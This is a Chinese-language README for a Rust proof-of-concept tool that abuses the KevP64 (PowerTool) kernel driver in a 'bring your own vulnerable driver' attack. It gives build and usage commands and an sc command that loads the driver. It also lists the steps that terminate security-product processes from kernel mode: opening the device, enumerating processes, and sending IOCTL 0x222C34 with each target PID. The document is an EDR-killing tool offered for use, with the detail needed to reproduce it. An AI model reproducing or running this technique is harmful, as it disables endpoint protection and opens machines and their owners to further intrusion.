# spiderkiller-rs

针对 KevP64（PowerTool）驱动的 BYOVD POC。

## 编译

```powershell
# 需要 Rust stable + MSVC 工具链（x86_64-pc-windows-msvc）
cargo build --release
```

## 用法

```
spiderkiller-rs.exe start
```

前提条件：
- 管理员权限
- `kEvP64.sys` 已加载（`sc create kevp64 type=kernel binPath=<路径>\kEvP64.sys && sc start kevp64`）

## 工作原理

1. 以 `GENERIC_READ|GENERIC_WRITE` 调用 `CreateFile` 打开 `\\.\KevP64`。
2. 通过 `CreateToolhelp32Snapshot` 枚举当前运行进程。
3. 对每个匹配的安全产品进程发送 `DeviceIoControl(handle, 0x222C34, &pid, 4, ...)`。
4. 驱动在内核态执行 `ZwTerminateProcess`，绕过用户态自保护。
